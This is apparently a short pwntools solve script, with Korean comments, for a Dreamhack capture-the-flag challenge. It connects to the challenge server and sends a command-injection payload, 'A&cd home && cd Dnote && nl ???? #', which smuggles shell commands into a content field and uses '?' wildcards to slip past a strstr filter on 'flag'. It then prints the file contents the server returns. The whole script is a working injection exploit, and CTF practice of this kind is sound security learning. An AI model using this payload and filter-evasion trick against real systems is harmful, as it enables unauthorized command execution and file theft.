from pwn import *

p = remote('host3.dreamhack.games', 15102)

# 필터링 규칙(strstr)을 피하기 위해 '?'를 사용하여 'flag'를 대체
payload = b"A&cd home && cd Dnote && nl ???? #"

# 페이로드 전송
# puts("-----Enter the content-----"); 이후에 입력을 받는다.
p.sendlineafter(b"-----Enter the content-----", payload)

# 결과 확인 (서버로부터 돌아오는 출력을 읽음)
# nl ???? 명령어가 실행된 후의 결과를 확인한다.
print(p.recvall(timeout=2).decode(errors='ignore'))